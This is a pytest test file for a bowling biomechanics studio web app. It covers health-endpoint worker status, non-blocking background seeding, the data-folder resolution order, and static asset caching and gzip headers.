def test_health_reports_worker_status(studio_data_dir: Path, fake_worker: FakeWorker) -> None:
    app = create_app(data_root=studio_data_dir, seed_demo=True, gpu_worker_url="http://fake-worker")
    h = make_client(app).get("/api/health").json()
    assert h["gpu_worker"]["status"] == "ready" and h["pose_engine"] == "remote_gpu_worker"
    app.state.jobs.shutdown()
    plain = create_app(data_root=studio_data_dir, seed_demo=True)
    h2 = make_client(plain).get("/api/health").json()
    assert h2["gpu_worker"]["status"] == "cold" and h2["pose_engine"] == "cpu_recompute_only"
    plain.state.jobs.shutdown()


# ---- F-20, F-27: startup, deployment, performance ---------------------------------------------------------------

def test_background_seeding_does_not_block_startup(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    import bowling_biomech.server.app as app_mod

    def slow_seed(*args: Any, **kwargs: Any) -> str:
        time.sleep(1.5)
        return "ses_demo"

    monkeypatch.setattr(app_mod, "seed_demo_session", slow_seed)
    t0 = time.perf_counter()
    app = create_app(data_root=tmp_path / "fresh", seed_demo=True, seed_in_background=True)
    assert time.perf_counter() - t0 < 1.0
    client = make_client(app)
    assert client.get("/api/health").json()["samples"]["status"] == "running"
    deadline = time.monotonic() + 10
    while client.get("/api/health").json()["samples"]["status"] != "ready":
        assert time.monotonic() < deadline
        time.sleep(0.1)
    app.state.jobs.shutdown()


def test_data_folder_resolution_order(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    from bowling_biomech import cli
    from bowling_biomech.server.app import resolve_data_root

    home = tmp_path / "home"
    work = tmp_path / "work"
    work.mkdir()
    monkeypatch.setenv("HOME", str(home))
    monkeypatch.chdir(work)

    # 3. Nothing set and no legacy database: the per-user folder
    assert resolve_data_root() == (home / ".sportsposture" / "studio", "default")

    # 2. A legacy ./data/studio/studio.db in the working directory wins over the per-user folder
    (work / "data" / "studio").mkdir(parents=True)
    assert resolve_data_root()[1] == "default"  # the folder alone is not enough, the database must exist
    (work / "data" / "studio" / "studio.db").write_bytes(b"")
    root, source = resolve_data_root()
    assert source == "legacy" and root.resolve() == (work / "data" / "studio").resolve()

    # The CLI prints one notice and pins the folder for the server process
    printed: List[str] = []
    monkeypatch.setattr(cli.console, "print", lambda msg, *a, **k: printed.append(str(msg)))
    cli_root = cli._prepare_studio_env("127.0.0.1", None, None)
    assert cli_root.resolve() == (work / "data" / "studio").resolve()
    assert len(printed) == 1 and "older default" in printed[0] and "mv " in printed[0]
    import os

    assert Path(os.environ["STUDIO_DATA_DIR"]).resolve() == (work / "data" / "studio").resolve()

    # 1. STUDIO_DATA_DIR beats everything
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path / "explicit"))
    assert resolve_data_root() == (tmp_path / "explicit", "env")


def test_root_without_built_ui_explains_the_build(studio_data_dir: Path, monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.setenv("STUDIO_WEB_DIST", str(tmp_path / "no_dist"))
    app = create_app(data_root=studio_data_dir, seed_demo=True)
    r = make_client(app).get("/")
    assert r.status_code == 200 and "npm run build" in r.text
    app.state.jobs.shutdown()


def test_built_ui_caching_and_json_gzip(studio_data_dir: Path, monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    dist = tmp_path / "dist"
    (dist / "assets").mkdir(parents=True)
    (dist / "index.html").write_text("<!doctype html><title>Studio</title>", encoding="utf-8")
    (dist / "assets" / "index-abc123.js").write_text("console.log(1);" * 200, encoding="utf-8")
    monkeypatch.setenv("STUDIO_WEB_DIST", str(dist))
    app = create_app(data_root=studio_data_dir, seed_demo=True)
    client = make_client(app)
    assert "no-store" in client.get("/").headers["cache-control"]
    asset = client.get("/assets/index-abc123.js")
    assert asset.headers["cache-control"] == "public, max-age=31536000, immutable"
    det = client.get("/api/deliveries/del_demo_side_240", headers={"Accept-Encoding": "gzip"})
    assert det.headers.get("content-encoding") == "gzip"
    vid = client.get("/api/deliveries/del_demo_side_240/video", headers={"Accept-Encoding": "gzip", "Range": "bytes=0-99"})
    assert vid.status_code == 206 and "content-encoding" not in vid.headers
    app.state.jobs.shutdown()
